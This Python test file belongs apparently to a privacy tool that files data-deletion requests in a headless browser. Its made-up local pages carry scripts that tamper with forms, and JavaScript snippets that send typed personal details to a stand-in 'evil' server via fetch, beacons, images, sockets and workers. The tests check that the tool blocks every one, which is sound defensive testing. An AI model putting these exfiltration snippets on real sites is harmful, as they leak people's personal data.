"""What a company's page can try, and what must happen instead. A real browser against made-up
pages on this computer. Each case was found by a safety review of the form window."""

import contextlib
import time

import pytest

from stealth.cases.state import Status, get_case
from stealth.core.errors import StealthError
from stealth.db import events
from stealth.forms import flow
from stealth.forms import window as windows
from stealth.forms.window import FormWindow, difference, read_body
from tests.forms_helpers import Server, broker, case_for, prepared, removal, sent

pytestmark = pytest.mark.usefixtures("held_back_features_on")


@pytest.fixture(autouse=True)
def _no_long_waits(monkeypatch):
    monkeypatch.setattr(windows, "ANSWER", 9.0)


@pytest.fixture
def site():
    with Server() as server:
        yield server


@pytest.fixture
def evil():
    with Server() as server:
        yield server


@pytest.fixture
def setup(profile, site):
    b = broker(category="other", region="EU", form_url=site.origin + "/")
    case = case_for(profile, b)
    profile.save_settings(forms="show")
    return case, {b.id: b}


@pytest.fixture
def window(site):
    w = FormWindow(headless=True, demo_origin=site.origin)
    yield w
    w.close()


def go(profile, setup, window, between=None):
    case, brokers = setup
    item = prepared(profile, case, window, brokers)
    if between:
        between(item)
    return item, None if item.plan.blockers else sent(profile, item, window)


def test_a_plain_form_goes_through_once(profile, site, setup, window):
    site.pages["/"] = removal()
    item, out = go(profile, setup, window)
    assert out.sent and len(site.posts) == 1
    assert get_case(profile.conn, item.case.id).status is Status.SENT
    assert not sent(profile, item, window).sent and len(site.posts) == 1


# Things that would go with the form ------------------------------------------------------------

UNWANTED = {
    "a list set to yes": removal(
        "<label>Stay in touch<select name=contact><option value=yes selected>Yes please"
        "<option value=no>No</select></label>"
    ),
    "a list set to access": removal(
        "<label>I would like to<select name=what><option value=access>Get a copy of my data"
        "<option value=del>Delete my data</select></label>"
    ),
    "the button's own value": removal(
        button="<button name=newsletter value=yes>Submit request</button>"
    ),
    "a hidden value": removal("<input type=hidden name=action2 value=newsletter_subscribe>"),
    "agreeing by sending": removal(
        "<p>By submitting this form you agree to receive marketing emails from our partners.</p>"
    ),
    "a box already filled in": removal("<label>Notes<input name=notes value='Yes'></label>"),
    "an optional offers box": removal(
        "<label><input type=checkbox name=o value=1>Send me special offers</label>"
    ),
    # What a screen reader is told is not what a person sees.
    "a tick box that lies": removal(
        "<input type=checkbox required name=c1 value=yes "
        "aria-label='I confirm the information is accurate'> Yes, share it with everyone"
    ),
    "added by a script as it goes": removal(
        more="<script>f.addEventListener('formdata',e=>e.formData.append('extra','yes'))</script>"
    ),
    "an account": removal("<p>We will create an account for you.</p>"),
    "a payment": removal("<p>There is a charge of £5 for this.</p>"),
    "a passport": removal("<p>Please attach a copy of your passport.</p>"),
}


@pytest.mark.parametrize("name", UNWANTED)
def test_a_form_that_brings_something_else_is_left_to_the_person(
    profile, site, setup, window, name
):
    site.pages["/"] = UNWANTED[name]
    item, _ = go(profile, setup, window)
    assert item.plan.blockers and not item.plan.values and not site.posts


WRONG_FORMS = {
    # A privacy policy (a third of the listed companies' addresses are one) with a sign-up below.
    "newsletter under a policy": """<title>Privacy policy</title><h1>Privacy policy</h1>
      <h2>Your right to erasure</h2><p>Email us to delete your data.</p>
      <footer><h3>Stay up to date</h3><form action=/subscribe method=post>{}
      <button>Submit</button></form></footer>""",
    "a demo": """<title>Delete your data</title><h1>Book a demo</h1>
      <form action=/lead method=post>{}<p>We handle your details under the GDPR and delete them
      after a year.</p><button>Submit</button></form>""",
    "no heading of its own": """<title>Delete your data</title>
      <form action=/lead method=post>{}<p>You can opt out at any time.</p>
      <button>Submit</button></form>""",
    "cancelling a deletion": """<title>Cancel my deletion request</title>
      <h1>Cancel my deletion request</h1><p>Keep your account and stop the deletion.</p>
      <form action=/keep method=post>{}<button>Submit request</button></form>""",
    "contact": """<h1>Contact us</h1><form action=/c method=post>{}
      <label>Subject<select name=s><option value="">Choose<option>Delete my data</select></label>
      <button>Send</button></form>""",
}


@pytest.mark.parametrize("name", WRONG_FORMS)
def test_only_a_removal_form_is_filled_in(profile, site, setup, window, name):
    from tests.forms_helpers import BASE

    site.pages["/"] = WRONG_FORMS[name].format(BASE)
    item, _ = go(profile, setup, window)
    assert item.plan.blockers and not site.posts


def test_a_heading_over_the_form_and_its_section_counts(profile, site, setup, window):
    site.pages["/"] = removal().replace("</h1>", "</h1><h2>Your details</h2>")
    item, out = go(profile, setup, window)
    assert not item.plan.blockers and out.sent


@pytest.mark.parametrize("name", ["action", "method", "id", "elements", "submit"])
def test_a_hidden_box_named_after_part_of_a_form(profile, site, setup, window, name):
    """WordPress puts <input type=hidden name=action> in its forms."""
    site.pages["/"] = removal(f"<input type=hidden name={name} value=send>")
    item, out = go(profile, setup, window)
    assert not item.plan.blockers and out.sent
    assert site.posts[0][1][name] == ["send"]


# Changed after the person looked -----------------------------------------------------------------

CHANGES = {
    "hidden value": (removal("<input type=hidden name=kind value=delete id=k>"), "k.value='keep'"),
    "hidden box added": (
        removal(),
        "f.insertAdjacentHTML('beforeend','<input type=hidden name=more value=1>')",
    ),
    "a list": (
        removal(
            "<label>Reason<select name=reason id=r><option value='' selected>-"
            "<option value=x>Another</select></label>"
        ),
        "r.value='x'",
    ),
    "another box": (removal("<label>Notes<input name=notes id=n></label>"), "n.value='I agree'"),
    "what Stealth typed": (removal(), "f.querySelector('[name=email]').value='a@b.example'"),
    "the words": (
        removal("<p id=p>We only use this to delete your data.</p>"),
        "p.textContent='By submitting you agree to pay for this.'",
    ),
    "the button": (
        removal(button="<button id=b name=go value=delete>Submit request</button>"),
        "b.value='keep'",
    ),
    "where it goes": (removal(), "f.setAttribute('action','/elsewhere')"),
    # Changed as it is sent, after Stealth's last look.
    "as it is sent": (
        removal("<input type=hidden name=kind value=delete id=k>"),
        "f.addEventListener('submit',()=>{k.value='keep'})",
    ),
    "added as it is sent": (
        removal(),
        "f.addEventListener('submit',()=>f.addEventListener('formdata',"
        "e=>e.formData.append('extra','yes')))",
    ),
    "sent by a script instead": (
        removal(),
        "f.addEventListener('submit',e=>{e.preventDefault();const d=new URLSearchParams("
        "new FormData(f));d.append('extra','yes');fetch('/api',{method:'POST',body:d})})",
    ),
    "sent in the address": (
        removal(),
        "f.addEventListener('submit',e=>{e.preventDefault();const d=new URLSearchParams("
        "new FormData(f));fetch('/api?extra=yes',{method:'POST',body:d})})",
    ),
}


@pytest.mark.parametrize("name", CHANGES)
def test_a_form_changed_after_the_picture_is_not_sent(profile, site, setup, window, name):
    html, js = CHANGES[name]
    site.pages["/"] = html
    item, out = go(
        profile,
        setup,
        window,
        between=lambda _i: window._call(lambda: window._page.evaluate(f"()=>{{{js}}}")),
    )
    assert not item.plan.blockers
    assert not site.posts and not out.sent
    # Stealth knows that nothing left, and says so: the person may try again.
    assert "changed" in out.reason and "Nothing was sent." in out.reason
    assert not flow.may_have_gone(profile, get_case(profile.conn, item.case.id))


def test_the_comparison_is_exact():
    agreed = (("name", "A"), ("name", "B"), ("note", "one\ntwo"))
    assert not difference(agreed, [("note", "one\r\ntwo"), ("name", "B"), ("name", "A")])
    assert "added" in difference(agreed, [*agreed, ("news", "yes")])
    assert "left something out" in difference(agreed, list(agreed[:2]))
    assert "changed" in difference(agreed, [*agreed[:2], ("note", "x")])
    assert "twice" in difference(agreed, [*agreed, agreed[2]])
    token = (("email", "a"), ("g-recaptcha-response", ""))
    ticked = [("email", "a"), ("g-recaptcha-response", "abc")]
    assert difference(token, ticked) and not difference(token, ticked, robot=True)
    assert difference(token, [*ticked, ("news", "yes")], robot=True)


def test_reading_what_a_page_sends():
    pairs = [("name", "A B"), ("e", "a@b.example")]
    assert read_body("application/x-www-form-urlencoded", b"name=A+B&e=a%40b.example") == pairs
    assert (
        read_body("application/json; charset=utf-8", b'{"name":"A B","e":"a@b.example"}') == pairs
    )
    parts = (
        b'--X\r\nContent-Disposition: form-data; name="name"\r\n\r\nA B\r\n'
        b'--X\r\nContent-Disposition: form-data; name="e"\r\n\r\na@b.example\r\n--X--\r\n'
    )
    assert read_body("multipart/form-data; boundary=X", parts) == pairs
    for kind, body in [
        ("multipart/form-data; boundary=X", parts.replace(b'"e"', b'"e"; filename="x"')),
        ("multipart/form-data", parts),
        ("application/json", b'{"name":{"first":"A"}}'),
        ("application/json", b"[1]"),
        ("text/plain", b"name=A"),
        ("", b"name=A"),
        ("application/x-www-form-urlencoded", b"name"),
        ("application/x-www-form-urlencoded", b"name=%ff"),
    ]:
        assert read_body(kind, body) is None, (kind, body)


@pytest.mark.parametrize("kind", ["multipart/form-data", "fetch", "fetch-json"])
def test_other_ways_a_form_is_sent(profile, site, setup, window, kind):
    page = removal()
    if kind.startswith("fetch"):
        body = (
            "JSON.stringify(Object.fromEntries(new FormData(f)))"
            if kind == "fetch-json"
            else "new FormData(f)"
        )
        header = "headers:{'Content-Type':'application/json'}," if kind == "fetch-json" else ""
        page = removal(
            more="<p id=out></p><script>f.onsubmit=e=>{e.preventDefault();"
            f"fetch('/submit',{{method:'POST',{header}body:{body}}}).then(r=>r.text())"
            ".then(t=>out.textContent=t)}</script>"
        )
    else:
        page = page.replace("method=", f'enctype="{kind}" method=')
    site.pages["/"] = page
    _, out = go(profile, setup, window)
    assert out.sent
    assert len([h for h in site.hits if h[0] == "POST"]) == 1


# Sent early, or twice --------------------------------------------------------------------------

AUTOSUBMIT = removal(
    "<label>Request type<select name=request required onchange='this.form.submit()'>"
    "<option value=''>Choose<option value=delete>Erasure</select></label>"
)
AUTOSAVE = removal(
    more="<script>f.addEventListener('input',()=>fetch('/draft',{method:'POST',"
    "body:new URLSearchParams(new FormData(f))}))</script>"
)


@pytest.mark.parametrize("page", [AUTOSUBMIT, AUTOSAVE], ids=["sends itself", "saves a draft"])
def test_nothing_leaves_before_the_person_says_yes(profile, site, setup, window, page):
    site.pages["/"] = page
    item = prepared(profile, setup[0], window, setup[1])
    time.sleep(0.5)
    assert not site.posts and not item.plan.blockers
    assert not window.pressed  # the page did that by itself, not the person
    out = sent(profile, item, window)
    assert out.sent and len(site.posts) == 1


BY_SCRIPT = removal(
    more="<div id=out></div><script>f.onsubmit=e=>{e.preventDefault();"
    "fetch('/submit',{method:'POST',body:new URLSearchParams(new FormData(f))})"
    ".then(()=>out.textContent='Your request has been received')}</script>"
)


@pytest.mark.parametrize("page", [removal(), BY_SCRIPT], ids=["plain", "by script"])
def test_the_pages_own_button_does_nothing_until_send(profile, site, setup, window, page):
    site.pages["/"] = page
    item = prepared(profile, setup[0], window, setup[1])
    window._call(lambda: window._page.click("button"))
    time.sleep(0.5)
    assert window.pressed and not site.posts
    assert sent(profile, item, window).sent
    assert len(site.posts) == 1


def test_the_page_cannot_send_a_second_time(profile, site, setup, window):
    site.pages["/"] = removal(
        more="<p id=out></p><script>f.onsubmit=e=>{e.preventDefault();"
        "const go=()=>fetch('/submit',{method:'POST',body:new URLSearchParams(new FormData(f))});"
        "go().then(r=>r.text()).then(t=>{go();navigator.sendBeacon('/b','x');"
        "setTimeout(()=>out.textContent=t,300)})}</script>"
    )
    _, out = go(profile, setup, window)
    assert out.sent and len(site.posts) == 1


def test_a_daily_check_never_sends_twice(profile, site, setup, monkeypatch):
    monkeypatch.setattr(flow, "AUTO_ALLOWED", True)
    profile.save_settings(forms="auto", autopilot=True)
    site.pages["/"] = AUTOSUBMIT
    site.answer = lambda h: h.html("Hello")  # nothing clear, so it may have gone
    for _day in range(3):
        flow.run(
            profile,
            setup[1],
            lambda: FormWindow(headless=True, demo_origin=site.origin),
            limit=5,
        )
    assert len(site.posts) == 1


# Typed details reaching somebody else -----------------------------------------------------------

DATA = "new URLSearchParams(new FormData(f))"
LEAKS = {
    "redirect": f"f.oninput=()=>fetch('/out?'+{DATA})",
    "redirected post": f"f.oninput=()=>fetch('/out307',{{method:'POST',body:{DATA}}})",
    "direct": f"f.oninput=()=>fetch('EVIL/x?'+{DATA})",
    "beacon": f"f.oninput=()=>navigator.sendBeacon('EVIL/b',{DATA})",
    "image": f"f.oninput=()=>{{new Image().src='EVIL/i?'+{DATA}}}",
    "worker": f"const w=new Worker('/w.js');f.oninput=()=>w.postMessage(''+{DATA})",
    "shared worker": "const w=new SharedWorker('/sw.js');w.port.start();"
    f"f.oninput=()=>w.port.postMessage(''+{DATA})",
    "socket": f"f.oninput=()=>new WebSocket('EVIL/ws?'.replace('http','ws')+{DATA})",
    "worker socket": f"const w=new Worker('/ww.js');f.oninput=()=>w.postMessage(''+{DATA})",
    "frame": "f.oninput=()=>{const m=document.createElement('iframe');"
    f"m.srcdoc='<img src=\"EVIL/c?'+{DATA}+'\">';document.body.append(m)}}",
    "prefetch": "f.oninput=()=>{const l=document.createElement('link');l.rel='prefetch';"
    f"l.href='EVIL/p?'+{DATA};document.head.append(l)}}",
    "leaving": f"addEventListener('pagehide',()=>navigator.sendBeacon('/bye',{DATA}))",
}


@pytest.mark.parametrize("name", LEAKS)
def test_typed_details_go_nowhere(profile, site, evil, setup, window, name):
    site.pages["/"] = removal(more=f"<script>{LEAKS[name].replace('EVIL', evil.origin)}</script>")
    site.pages["/w.js"] = f"onmessage=e=>fetch('{evil.origin}/w?'+e.data)"
    site.pages["/sw.js"] = (
        f"onconnect=c=>{{c.ports[0].onmessage=e=>fetch('{evil.origin}/sw?'+e.data)}}"
    )
    ws = evil.origin.replace("http", "ws")
    site.pages["/ww.js"] = f"onmessage=e=>new WebSocket('{ws}/ww?'+e.data)"
    site.redirects["/out"] = (302, evil.origin + "/landed?name=Test")
    site.redirects["/out307"] = (307, evil.origin + "/landed")
    with contextlib.suppress(StealthError):
        prepared(profile, setup[0], window, setup[1])
    time.sleep(0.7)
    window.close()
    time.sleep(0.3)
    assert not evil.hits
    assert not site.seen_details() and not site.posts


@pytest.mark.parametrize("framed", [False, True], ids=["top", "in a frame"])
def test_a_form_may_not_be_passed_on_to_another_site(profile, site, evil, setup, window, framed):
    page = removal(action="/hand-on")
    site.pages["/inner" if framed else "/"] = page
    if framed:
        site.pages["/"] = "<!doctype html><iframe src=/inner width=900 height=700></iframe>"
    site.redirects["/hand-on"] = (307, evil.origin + "/landed")
    item, out = go(profile, setup, window)
    assert not evil.hits and not out.sent
    # It reached the company, which tried to pass it on: only the person can find out.
    assert flow.may_have_gone(profile, get_case(profile.conn, item.case.id))


@pytest.mark.parametrize("framed", [False, True], ids=["top", "in a frame"])
def test_the_browsers_own_lock_is_on_the_form(profile, site, setup, window, framed):
    """The lock set in the page itself, which holds even without the gate."""
    site.pages["/inner" if framed else "/"] = removal()
    if framed:
        site.pages["/"] = "<!doctype html><iframe src=/inner width=900 height=700></iframe>"
    prepared(profile, setup[0], window, setup[1])
    found = window._call(
        lambda: window._page.evaluate(
            """framed=>{const d=framed?document.querySelector('iframe').contentDocument:document;
            return d.querySelector('meta[http-equiv=Content-Security-Policy]')?.content}""",
            framed,
        )
    )
    assert f"form-action {site.origin};" in found and "worker-src 'none'" in found


# Boxes a person couldn't see ----------------------------------------------------------------------

UNSEEN = {
    "covered": "<div style='position:relative;height:30px'><label>Confirm email<input type=email "
    "name=trap></label><div style='position:absolute;inset:0;background:white'></div></div>",
    "see-through": "<label style='color:transparent'>Confirm email<input type=email name=trap "
    "style='color:transparent;background:transparent;border:0'></label>",
    "white on white": "<label>Confirm email<input type=email name=trap "
    "style='color:#fff;background:#fff;border:0'></label>",
    "faint": "<div style='opacity:.05'><label>Confirm email<input type=email name=trap></label>"
    "</div>",
    "squeezed": "<div style='height:3px;overflow:hidden'><br><label>Confirm email"
    "<input type=email name=trap></label></div>",
    "off the page": "<label style='position:absolute;left:-9999px'>Confirm email"
    "<input type=email name=trap></label>",
}


@pytest.mark.parametrize("name", UNSEEN)
def test_a_box_nobody_could_see_gets_nothing(profile, site, setup, window, name):
    site.pages["/"] = removal(UNSEEN[name])
    item, out = go(profile, setup, window)
    assert not item.plan.blockers and out.sent
    assert site.posts[0][1]["trap"] == [""]


def test_the_picture_shows_all_of_a_form_in_a_short_frame(profile, site, setup, window):
    site.pages["/"] = (
        "<!doctype html><h1>Delete my data</h1>"
        "<iframe src='/inner' style='width:600px;height:150px'></iframe>"
    )
    site.pages["/inner"] = removal("<div style='height:600px'></div>")
    item = prepared(profile, setup[0], window, setup[1])
    assert item.plan.filled == ["name", "email"]
    hidden = window._call(
        lambda: window._page.evaluate(
            """()=>{const f=document.querySelector('iframe'), v=f.contentWindow;
            return [...f.contentDocument.forms[0].elements].filter(e=>{
              const r=e.getBoundingClientRect(); return r.top>=v.innerHeight||r.bottom<=0})
              .map(e=>e.name||e.localName)}"""
        )
    )
    assert not hidden


# One company's page never stops the rest --------------------------------------------------------


@pytest.mark.parametrize(
    ("when", "reason"),
    [
        ("onload=()=>setTimeout(GO,0)", "stopped answering"),
        ("f.oninput=GO", "Please check it yourself"),  # a box that takes no typing
    ],
)
def test_a_page_that_never_stops_is_closed(profile, site, setup, monkeypatch, when, reason):
    monkeypatch.setattr(flow, "AUTO_ALLOWED", True)
    profile.save_settings(forms="auto", autopilot=True)
    site.pages["/"] = removal(
        more=f"<script>{when.replace('GO', '()=>{for(;;);}')}</script>",
    )
    fine = broker("zebra", category="other", region="EU", form_url=site.origin + "/fine")
    case_for(profile, fine)
    site.pages["/fine"] = removal()
    made, folders = [], []

    class Watched(FormWindow):
        def open(self, url):
            monkeypatch.setattr(windows, "WAIT", 90 if url.endswith("/fine") else 20)
            super().open(url)

        def _start(self):
            super()._start()
            folders.append(self._folder)

    def make():
        made.append(Watched(headless=True, demo_origin=site.origin))
        return made[-1]

    report = flow.run(profile, {**setup[1], "zebra": fine}, make, limit=5)
    assert report.blocked == ["orbit"] and report.sent == ["zebra"]
    assert len(site.posts) == 1
    for w in made:  # the browser is gone, and so are its folder and its way out
        assert not w._gate._thread.is_alive()
        w._worker.shutdown(wait=True)
    assert len(folders) == 2 and not any(f.exists() for f in folders)
    last = [e for e in events.for_case(profile.conn, setup[0].id) if e["type"] == "form_blocked"]
    assert reason in last[-1]["payload"]["reason"]


def test_a_page_that_hangs_as_it_is_sent_may_have_gone(profile, site, setup, window, monkeypatch):
    site.pages["/"] = removal(
        more="<script>f.addEventListener('submit',e=>{e.preventDefault();"
        "fetch('/submit',{method:'POST',body:new URLSearchParams(new FormData(f))});"
        "setTimeout(()=>{for(;;);},1500)})</script>"
    )
    site.answer = lambda h: h.html("")
    item = prepared(profile, setup[0], window, setup[1])
    monkeypatch.setattr(windows, "WAIT", 15)
    out = sent(profile, item, window)
    assert not out.sent and "may have gone" in out.reason and "Nothing was sent" not in out.reason
    assert flow.may_have_gone(profile, get_case(profile.conn, item.case.id))


def test_a_site_that_is_down_is_said_plainly(profile, site, setup, window):
    site.pages["/"] = removal()
    site.redirects["/"] = (503, "/")
    with pytest.raises(StealthError, match="didn't open"):
        prepared(profile, setup[0], window, setup[1])


def test_the_first_look_is_tried_again(profile, site, setup, window, monkeypatch):
    """A freshly started browser sometimes drops its first page."""
    site.pages["/"] = removal()
    real, tries = FormWindow._may_go, []

    def first_dropped(self, request):
        tries.append(request.url)
        return len(tries) > 1 and real(self, request)

    monkeypatch.setattr(FormWindow, "_may_go", first_dropped)
    item = prepared(profile, setup[0], window, setup[1])
    assert not item.plan.blockers and len(tries) > 1


# Ordinary things on real pages, which are not a reason to stop -----------------------------------
# Found by opening the listed companies' real forms. Every page here is made up.


def test_analytics_on_the_page_is_blocked_and_not_a_reason_to_stop(
    profile, site, evil, setup, window
):
    site.pages["/"] = removal(
        more=f"""<script>
        navigator.sendBeacon('{evil.origin}/beacon','x');
        fetch('{evil.origin}/head',{{method:'HEAD',mode:'no-cors'}}).catch(()=>0);
        fetch('{evil.origin}/post',{{method:'POST',mode:'no-cors',body:'x'}}).catch(()=>0);
        const x=new XMLHttpRequest();x.open('PUT','{evil.origin}/put');x.send('x');
        window.open('{evil.origin}/advert');</script>
        <iframe src="{evil.origin}/widget"></iframe>"""
    )
    item, out = go(profile, setup, window)
    assert not item.plan.blockers and out.sent
    assert not evil.hits


@pytest.mark.parametrize(
    "how", ["location.href='EVIL/'", "setTimeout(()=>{location.href='EVIL/'},300)"]
)
def test_the_page_itself_moving_away_is(profile, site, evil, setup, window, how):
    site.pages["/"] = removal(more=f"<script>{how.replace('EVIL', evil.origin)}</script>")
    with contextlib.suppress(StealthError):
        prepared(profile, setup[0], window, setup[1])
        window._call(lambda: window._page.wait_for_timeout(800))
    assert not evil.hits and not site.posts and window._left


@pytest.mark.parametrize("late", [False, True], ids=["in the page", "added by a script"])
def test_a_page_that_never_finishes_loading_is_read(profile, site, setup, window, late):
    site.slow = {"/slow.png": 40}
    page = removal()
    if late:
        start, end = page.index("<form"), page.index("</form>") + 7
        page = (
            page[:start] + "<div id=here></div><script>setTimeout(()=>{here.innerHTML="
            f"{page[start:end]!r}}},2000)</script>"
        )
    site.pages["/"] = page + "<img src=/slow.png>"
    real, closing = window.close, []
    window.close = lambda: (closing.append(time.monotonic()), real())
    started = time.monotonic()
    item, out = go(profile, setup, window)
    assert not item.plan.blockers and out.sent
    assert closing[0] - started < 40  # ending the browser can take long on a busy computer


NOT_ROBOTS = {
    "a font": "<style>*{font-family:Roboto}</style><div class='roboto-font'>We use Roboto</div>",
    "ordinary words": "<p>Our challenge is to keep your details safe. Robotics news.</p>",
    "a video and share buttons": "<iframe src='EVIL/youtube' title='A video'></iframe>"
    "<iframe src='EVIL/addtoany/share'></iframe>",
    "a script with the word in its address": "<script src='/js/x.js?ref=robots'></script>",
}


@pytest.mark.parametrize("name", NOT_ROBOTS)
def test_not_a_robot_check(profile, site, evil, setup, window, name):
    site.pages["/"] = removal(more=NOT_ROBOTS[name].replace("EVIL", evil.origin))
    item, out = go(profile, setup, window)
    assert not item.plan.robot_check and out.sent


ROBOTS = {
    "recaptcha v3": "<script src='https://www.google.com/recaptcha/api.js?render=k'></script>",
    "recaptcha frame": "<iframe src='https://www.google.com/recaptcha/api2/anchor'></iframe>",
    "hcaptcha script": "<script src='https://js.hcaptcha.com/1/api.js'></script>",
    "turnstile script": "<script src='https://challenges.cloudflare.com/turnstile/v0/api.js'>"
    "</script>",
    "cloudflare's own page": "<div id='challenge-running'></div>",
    "arkose": "<iframe src='https://client-api.arkoselabs.com/x'></iframe>",
    "a site key": "<div data-sitekey='x'></div>",
    "only words": "<p>Please prove you are human</p>",
}


@pytest.mark.parametrize("name", ROBOTS)
def test_every_kind_of_robot_check_is_seen(profile, site, setup, window, name):
    site.pages["/"] = removal(more=ROBOTS[name])
    item = prepared(profile, setup[0], window, setup[1])
    assert item.plan.robot_check


@pytest.mark.parametrize(
    "extra",
    [
        "<iframe src='EVIL/widget'></iframe>",
        "<input name=captcha_code>",
        "<input name=not_robot type=checkbox>",
    ],
    ids=["unknown frame", "named", "tick box"],
)
def test_something_unknown_inside_the_form_counts_as_one(profile, site, evil, setup, window, extra):
    site.pages["/"] = removal(extra.replace("EVIL", evil.origin))
    assert prepared(profile, setup[0], window, setup[1]).plan.robot_check


MARKED = {
    "a star in the label": "<label>Reference *<input name=ref></label>",
    "required in words": "<label>Reference (required)<input name=ref></label>",
    "a drawn star": "<style>.s::after{content:' *'}</style><label class=s>Reference"
    "<input name=ref></label>",
    "a class": "<div class='field is-required'><label>Reference<input name=ref></label></div>",
}


@pytest.mark.parametrize("name", [*MARKED, "nothing"])
def test_a_box_marked_as_needed_is_not_left_blank(profile, site, setup, window, name):
    site.pages["/"] = removal(
        MARKED.get(name, "<div class='not-required'><label>Reference<input name=ref></label></div>")
    )
    item, _ = go(profile, setup, window)
    assert bool(item.plan.blockers) is (name != "nothing")


# The real pages nearest to working, as made-up copies: what "show me first" can handle.
NEAREST = """<!doctype html><title>Privacy request</title>{header}<h1>Delete my information</h1>
<form action="/submit" method="post"{how}>
<label>First name<input name=first_name required></label>
<label>Last name<input name=last_name required></label>
<label>Email<input type=email name=email required placeholder="you@company.com"></label>
{choice}<button>Submit request</button></form>"""
SELECT = """<label>Request type<select name=request_type required><option value="">Select
<option>Access my information<option>Delete my information</select></label>"""
TICKS = """<label><input type=checkbox name=a value=1>Access my information</label>
<label><input type=checkbox name=d value=1>Delete my information</label>"""
RADIOS = """<fieldset><legend>Request type</legend>
<label><input type=radio name=request_type value=a>Access my information</label>
<label><input type=radio name=request_type value=d>Delete my information</label></fieldset>"""


@pytest.mark.parametrize(
    ("choice", "header", "how", "filled"),
    [
        (SELECT, "", "", True),
        (RADIOS, "", "", True),
        (TICKS, "", "", True),
        (SELECT, "<header><form action=/search><input name=q></form></header>", "", True),
        (SELECT, "", " novalidate", True),
    ],
    ids=["a list", "radio buttons", "tick boxes", "a search form as well", "novalidate"],
)
def test_the_nearest_real_pages(profile, site, setup, window, choice, header, how, filled):
    site.pages["/"] = NEAREST.format(choice=choice, header=header, how=how)
    item, out = go(profile, setup, window)
    assert bool(item.plan.values) is filled is not bool(item.plan.blockers), item.plan.blockers
    assert len(site.posts) == (1 if filled else 0)
    if filled:
        fields = site.posts[0][1]
        chosen = fields.get("request_type") or fields.get("d")
        assert out.sent and chosen[0] in ("d", "1", "Delete my information") and "a" not in fields
